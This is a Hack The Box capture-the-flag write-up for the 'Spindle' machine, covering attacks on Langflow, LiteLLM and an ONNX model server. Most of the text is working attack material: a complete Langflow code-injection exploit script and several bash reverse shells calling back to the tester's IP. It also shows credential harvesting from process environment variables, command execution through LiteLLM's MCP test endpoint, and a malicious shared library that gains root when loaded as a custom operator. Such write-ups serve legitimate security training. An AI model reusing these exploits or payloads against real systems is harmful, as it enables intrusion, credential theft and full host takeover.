---
title: "HTB - Spindle"
aliases:
  - Spindle HTB Writeup
tags:
  - HTB
  - CTF
  - Linux
  - Langflow
  - LiteLLM
  - ONNX
  - Privilege-Escalation
platform: Hack The Box
difficulty: Easy
os: Linux
status: Solved
---

# HTB - Spindle

> [!summary] Machine overview
> **Difficulty:** Easy  
> **Operating System:** Linux  
> **Main theme:** AI / LLM infrastructure  
> **Attack path:** Langflow RCE → Docker container → LiteLLM MCP command execution → host shell as `litellm` → ONNX custom operator loading → root.

## 1. Before starting

This write-up follows the Spindle walkthrough and the commands/output from my own completed session. The target IP can change when the HTB machine is restarted, so replace the example target and VPN IP if yours are different.

### IP addresses used in my session

| Name | Value | Meaning |
|---|---|---|
| Target IP (`RHOST`) | `10.129.9.252` | Spindle target |
| VPN IP (`LHOST`) | `10.10.14.248` | My Kali `tun0` address; reverse shells connect here |
| Hostname | `spindle.htb` | Virtual host used by the web service |

Check your own VPN address on Kali:

```bash
ip -4 addr show tun0
```

In the output, find the address after `inet`. In my session it was `10.10.14.248`.

> [!warning] Important
> In every reverse-shell command below, `10.10.14.248` is **my** VPN IP. Replace it with your own `tun0` IP. Do not use the target IP for the reverse-shell callback.

### Terminal names used in this write-up

- **Kali Terminal 1:** scanning, editing files, and running the Langflow exploit.
- **Kali Terminal 2:** Netcat listener for the `user` shell on port `4444`.
- **Kali Terminal 3:** Netcat listener for the `litellm` shell on port `4445`.
- **Kali Terminal 4:** Netcat listener for the root shell on port `4446`.
- **Remote shell:** the shell received from the target. The prompt tells you which account/container you are in.

Keep each listener open in its own Kali terminal. A listener must be started **before** running the command that connects back to it.

---

## 2. Reconnaissance

### 2.1 Add the target hostname

**Run on Kali Terminal 1.** Use the current target IP assigned by HTB. This is the IP from my session:

```bash
echo "10.129.9.252 spindle.htb" | sudo tee -a /etc/hosts
```

Confirm that the hostname resolves:

```bash
getent hosts spindle.htb
```

Expected address in my session:

```text
10.129.9.252 spindle.htb
```

### 2.2 Scan all TCP ports

```bash
nmap -p- --min-rate=1000 -Pn 10.129.9.252
```

The walkthrough found these open ports:

| Port | Service | Notes |
|---|---|---|
| `22/tcp` | SSH | OpenSSH |
| `80/tcp` | HTTP | nginx; redirects to `http://spindle.htb/` |

The website is a Langflow instance. The supplied walkthrough identifies the version as **Langflow 1.10.0**.

Open this address in a browser:

```text
http://spindle.htb/
```

---

## 3. Initial foothold - Langflow RCE

The walkthrough describes an unauthenticated Langflow exploit chain:

1. `/api/v1/auto_login` returns an access token when auto-login is enabled.
2. `/api/v1/validate/code` validates Python component code using execution behaviour that can run a command from a function's default argument.

### 3.1 Create the exploit script

**Run on Kali Terminal 1**, inside your Spindle working directory:

```bash
mkdir -p ~/Desktop/HTB/Spindle
cd ~/Desktop/HTB/Spindle
```

Create `exploit.py`:

```bash
cat > exploit.py <<'PY'
import argparse
from requests import get, post


def stage1(base_url: str) -> str:
    resp = get(base_url + '/api/v1/auto_login')
    return resp.json()['access_token']


def stage2(base_url: str, token: str, cmd: str):
    headers = {'Authorization': f'Bearer {token}'}
    data = {
        "code": (
            "\ndef exploit(\n"
            "    _=( lambda r: (_ for _ in ()).throw(Exception(f\"{r.stdout}{r.stderr}\")) )(\n"
            "        __import__('subprocess').run(%r, shell=True, capture_output=True, text=True)\n"
            "    )\n"
            "): \n"
            "    pass\n"
        ) % cmd
    }
    resp = post(base_url + '/api/v1/validate/code', headers=headers, json=data)
    print(f"HTTP status: {resp.status_code}")
    print(resp.text)


def main():
    parser = argparse.ArgumentParser()
    parser.add_argument('-u', '--url', required=True)
    parser.add_argument('-c', '--command', required=True)
    args = parser.parse_args()

    token = stage1(args.url)
    stage2(args.url, token, args.command)


if __name__ == '__main__':
    main()
PY
```

The important detail is `%r`: Python formats the command using its representation, escaping quotes so that a command containing nested quotes does not break the generated Python code.

### 3.2 Start the first listener

**Run on Kali Terminal 2:**

```bash
nc -lvnp 4444
```

Leave it listening.

### 3.3 Execute the Langflow exploit

**Run on Kali Terminal 1:**

```bash
cd ~/Desktop/HTB/Spindle
python3 exploit.py -u http://spindle.htb -c "bash -c 'bash -i >& /dev/tcp/10.10.14.248/4444 0>&1'"
```

Replace `10.10.14.248` with your own VPN IP if necessary.

A connection should appear in Kali Terminal 2. The prompt in my session was similar to:

```text
user@952f7dc9f296:/app$
```

Confirm the shell:

```bash
whoami
id
hostname
pwd
```

My session returned `user`, and the working directory was `/app` inside the Langflow container.

> [!note] Understanding the `id` output
> My container returned `uid=1000(user) gid=0(root) groups=0(root)`. This does **not** mean that I am root. The effective user ID is `1000`, and `whoami` returns `user`. This is still the container foothold, not the host root shell.

---

## 4. Find the LiteLLM gateway and its key

We are now inside the Langflow container as `user`.

### 4.1 Check the process environment

**Run in the remote `user@...:/app$` shell:**

```bash
cat /proc/1/environ | tr '\0' '\n' | grep -E 'OPENAI_API_KEY|OPENAI_API_BASE|LITELLM_MASTER_KEY'
```

My output contained:

```text
OPENAI_API_BASE=http://172.17.0.1:4000/v1
OPENAI_API_KEY=sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872
```

The base URL `172.17.0.1:4000` points to a service reachable through the Docker bridge gateway. The key shown above was reused successfully as the LiteLLM authorization key in my session.

> [!note] About `LITELLM_MASTER_KEY`
> In my session, the `grep` output did **not** show a separate `LITELLM_MASTER_KEY` line. The `OPENAI_API_KEY` value above nevertheless worked in the following LiteLLM request. Do not assume that the environment output must contain every variable mentioned in another person's walkthrough.

### 4.2 Confirm that the internal service is LiteLLM

**Still in the remote `user` shell:**

```bash
curl -s http://172.17.0.1:4000/
```

The response included the LiteLLM Swagger UI title:

```html
<title>LiteLLM API - Swagger UI</title>
```

This confirms that the internal gateway is reachable.

---

## 5. Pivot from the container to the Spindle host with LiteLLM

The LiteLLM MCP test endpoint accepts a stdio server configuration. In this challenge path, the `command` and `args` values cause a subprocess to run on the host.

### 5.1 Start the second listener

**Run on Kali Terminal 3:**

```bash
nc -lvnp 4445
```

Leave the listener running.

### 5.2 Send the MCP test request

**Run in the remote `user@...:/app$` shell.** Use the key exactly as it appeared in your environment output, and replace the callback IP with your own VPN IP:

```bash
curl -sS -X POST http://172.17.0.1:4000/mcp-rest/test/connection -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" -H "Content-Type: application/json" -d '{"transport":"stdio","command":"bash","args":["-c","bash -i >& /dev/tcp/10.10.14.248/4445 0>&1"]}'
```

This is deliberately written as **one line** to avoid shell line-continuation mistakes.

A connection should arrive in Kali Terminal 3. The prompt in my session was:

```text
litellm@spindle:/opt/litellm$
```

### 5.3 Confirm that we are on the host

**Run in the remote `litellm@spindle` shell:**

```bash
whoami && hostname
id
pwd
```

Expected values from my session:

```text
litellm
spindle
uid=1001(litellm) gid=1001(litellm) groups=1001(litellm)
```

We have now escaped the Langflow container and obtained a shell as `litellm` on the actual Spindle host.

### 5.4 Read the user flag

```bash
cat /home/litellm/user.txt
```

My user flag:

```text
f3113c6ecf386cc42d42a69b24dd6272
```

---

## 6. Privilege escalation - ONNX custom operator injection

The host runs an ONNX model server as root. The model directory is writable by `litellm`, and a systemd path unit watches the model manifest. When the manifest changes, systemd restarts the root-owned model server.

### 6.1 Inspect the model directory

**Run in the remote `litellm@spindle` shell:**

```bash
cd /var/lib/spindle/models/current
ls -la
ls -ld .
cat manifest.json
```

My directory permissions were:

```text
drwxrwx--- 2 litellm litellm ... .
```

The original manifest contained an empty custom operator list:

```json
"custom_ops": []
```

### 6.2 Inspect the systemd service and path unit

```bash
cat /etc/systemd/system/spindle-model-server.service
```

Important lines:

```ini
[Service]
Type=simple
User=root
WorkingDirectory=/opt/spindle/model-loader
ExecStart=/opt/spindle/model-loader/venv/bin/python3 /opt/spindle/model-loader/model_server.py
```

The model server runs as `root`.

Check the path watcher:

```bash
cat /etc/systemd/system/spindle-model-loader.path
```

Important lines:

```ini
[Path]
PathChanged=/var/lib/spindle/models/current/manifest.json
Unit=spindle-model-loader.service
```

Check the reload service:

```bash
cat /etc/systemd/system/spindle-model-loader.service
```

Important line:

```ini
ExecStart=/bin/systemctl restart spindle-model-server.service
```

### 6.3 Understand the privilege-escalation chain

1. The `litellm` user can write to `/var/lib/spindle/models/current/`.
2. The path unit watches `manifest.json` for changes.
3. A manifest change triggers `spindle-model-loader.service`.
4. That service restarts `spindle-model-server.service`.
5. The model server runs as root and loads custom operators listed in the manifest.
6. ONNX Runtime loads the shared library (`.so`). Its constructor function executes when the library is loaded.

The custom operator path is therefore an opportunity to make the root-owned process load our shared library.

### 6.4 Create the shared-library payload

First, make sure the remote shell is in the model directory:

```bash
cd /var/lib/spindle/models/current
```

Create `evil.c`:

```bash
cat > evil.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void pwn() {
    setuid(0);
    setgid(0);
    system("bash -c 'bash -i >& /dev/tcp/10.10.14.248/4446 0>&1' &");
}
EOF
```

Replace `10.10.14.248` with your own Kali VPN IP.

### 6.5 Compile the shared library

```bash
gcc -shared -fPIC -o evil.so evil.c
```

Verify that the file was created:

```bash
ls -lh evil.c evil.so
file evil.so
```

My verification showed an `ELF 64-bit LSB shared object, x86-64` file.

### 6.6 Start the root-shell listener

**Run on Kali Terminal 4 before changing the manifest:**

```bash
nc -lvnp 4446
```

Leave it listening.

### 6.7 Add `evil.so` to the manifest

**Run in the remote `litellm@spindle` shell**, from any directory. This command updates the correct manifest path:

```bash
python3 - <<'PY'
import json

path = '/var/lib/spindle/models/current/manifest.json'

with open(path) as f:
    manifest = json.load(f)

manifest['custom_ops'] = ['evil.so']

with open(path, 'w') as f:
    json.dump(manifest, f, indent=2)
PY
```

Confirm the change:

```bash
cat /var/lib/spindle/models/current/manifest.json
```

The end of the file should now show:

```json
"custom_ops": [
  "evil.so"
]
```

### 6.8 Receive the root shell

The path unit should detect the manifest change and restart the model server. Watch **Kali Terminal 4**, where port `4446` is listening.

In my session, the callback arrived as:

```text
root@spindle:/opt/spindle/model-loader#
```

Confirm root privileges:

```bash
whoami
id
hostname
```

My output confirmed:

```text
root
uid=0(root) gid=0(root) groups=0(root)
spindle
```

### 6.9 Read the root flag

From the root shell:

```bash
cat /root/root.txt
```

My root flag:

```text
f14ac1a661b41470c9a34d0646e66d3c
```

**Spindle completed - user and root flags obtained.**

---

## 7. Troubleshooting notes

> [!warning] Reverse-shell IP
> If the listener receives no connection, first check the Kali VPN address with `ip -4 addr show tun0`. The callback IP in the exploit must match that address.

### Problem: `bash: -H: command not found` or `bash: -d: command not found`

This happened when I pasted a multi-line `curl` command with spaces after the backslash (`\`). A backslash must be the **very last character on the line** to continue a shell command. The easiest fix is to use the one-line `curl` command in section 5.2.

### Problem: HTTP request hangs while starting a reverse shell

The exploit request may not return immediately because the command it starts is an interactive reverse shell. Check the separate Netcat listener terminal to see whether the connection arrived. Do not confuse a waiting HTTP request with proof that the exploit failed.

### Problem: `JSONDecodeError` from `exploit.py`

A response may be empty or not JSON. The script above prints `resp.text` instead of forcing `resp.json()`, so the raw response is visible and the script does not fail just because the response is not JSON.

### Problem: `bash: cannot set terminal process group` / `no job control`

These messages are normal for a basic Netcat reverse shell without a fully interactive TTY. They did not prevent command execution in my session.

### Problem: LiteLLM returns `401`

Check that:

- The `Authorization` header begins with `Bearer `.
- The key has no missing or extra characters.
- You copied the key from the current target's `/proc/1/environ` output.
- The `curl` command was pasted as one line without broken quotes.

### Problem: no root callback on port `4446`

Check these items in order:

1. The listener `nc -lvnp 4446` was started on Kali **before** editing the manifest.
2. `evil.so` exists and `file evil.so` identifies it as an x86-64 shared object.
3. The manifest contains `"custom_ops": ["evil.so"]`.
4. The `.so` and `manifest.json` are in `/var/lib/spindle/models/current/`.
5. The callback IP inside `evil.c` matches the current Kali `tun0` IP.

You can inspect the service state from the `litellm` shell with:

```bash
systemctl status spindle-model-loader.path spindle-model-loader.service spindle-model-server.service --no-pager
```

In my session, the model server showed a failure/restart after the custom library was loaded, and a `bash -i` process appeared in its cgroup. The decisive confirmation was the incoming connection on Kali port `4446` followed by `uid=0(root)`.

### Problem: `cd ../../.../` says `No such file or directory`

Use an absolute path instead:

```bash
cd /root
```

Or read the flag directly:

```bash
cat /root/root.txt
```

---

## 8. Attack-chain summary

```text
Kali
  |
  | HTTP :80 - spindle.htb
  v
Langflow 1.10.0
  |
  | /api/v1/auto_login
  | /api/v1/validate/code
  v
Docker container - user
  |
  | OPENAI_API_BASE = http://172.17.0.1:4000/v1
  | OPENAI_API_KEY discovered in /proc/1/environ
  v
LiteLLM on Docker host :4000
  |
  | POST /mcp-rest/test/connection
  v
Spindle host - litellm
  |
  | Writable model directory + systemd path watcher
  | manifest.json -> custom_ops: ["evil.so"]
  v
Root model server loads evil.so
  |
  v
Spindle host - root
```

## 9. Flags

| User | Flag |
|---|---|
| User | `f3113c6ecf386cc42d42a69b24dd6272` |
| Root | `f14ac1a661b41470c9a34d0646e66d3c` |

> [!info] Flag note
> These are the flags from my completed HTB session. Your own target instance may provide different flag values.

## 10. Key lessons

- A container shell and a host shell are different security boundaries. Always check `whoami`, `id`, and `hostname`.
- Process environment variables can reveal the live configuration used by an application.
- An internal service bound to a Docker bridge address can expose a path from a container to the host.
- A stdio-based integration that accepts a command must be treated as a sensitive process-execution feature.
- Native shared-library loading is powerful: constructor functions run when the library is loaded.
- A privileged model loader must not load user-writable native libraries or manifests.
- Systemd path units can turn file changes into privileged service actions.

---

## 11. Quick command reference

These are the main commands from the path, collected in one place. Use the detailed sections above for the correct terminal and timing.

```bash
# Kali: check VPN address
ip -4 addr show tun0

# Kali: map target hostname (replace target IP if it changed)
echo "10.129.9.252 spindle.htb" | sudo tee -a /etc/hosts

# Kali: scan
nmap -p- --min-rate=1000 -Pn 10.129.9.252

# Kali: first listener
nc -lvnp 4444

# Kali: run Langflow exploit
python3 exploit.py -u http://spindle.htb -c "bash -c 'bash -i >& /dev/tcp/10.10.14.248/4444 0>&1'"

# Container: discover gateway/key
cat /proc/1/environ | tr '\0' '\n' | grep -E 'OPENAI_API_KEY|OPENAI_API_BASE|LITELLM_MASTER_KEY'
curl -s http://172.17.0.1:4000/

# Kali: second listener
nc -lvnp 4445

# Container: pivot to host (replace VPN IP/key if needed)
curl -sS -X POST http://172.17.0.1:4000/mcp-rest/test/connection -H "Authorization: Bearer sk-fba04132aa321ee4ad92ede1cdbeda54009a90cc3f71c872" -H "Content-Type: application/json" -d '{"transport":"stdio","command":"bash","args":["-c","bash -i >& /dev/tcp/10.10.14.248/4445 0>&1"]}'

# Host: user flag
cat /home/litellm/user.txt

# Host: inspect model directory and systemd units
cd /var/lib/spindle/models/current
ls -la
cat manifest.json
cat /etc/systemd/system/spindle-model-server.service
cat /etc/systemd/system/spindle-model-loader.path
cat /etc/systemd/system/spindle-model-loader.service

# Host: create and compile shared library
cat > evil.c <<'EOF'
#include <stdlib.h>
#include <unistd.h>
__attribute__((constructor))
void pwn() {
    setuid(0);
    setgid(0);
    system("bash -c 'bash -i >& /dev/tcp/10.10.14.248/4446 0>&1' &");
}
EOF
gcc -shared -fPIC -o evil.so evil.c
file evil.so

# Kali: root listener (start before updating the manifest)
nc -lvnp 4446

# Host: set custom operator in manifest
python3 - <<'PY'
import json
p = '/var/lib/spindle/models/current/manifest.json'
with open(p) as f:
    m = json.load(f)
m['custom_ops'] = ['evil.so']
with open(p, 'w') as f:
    json.dump(m, f, indent=2)
PY

# Root shell: root flag
cat /root/root.txt
```
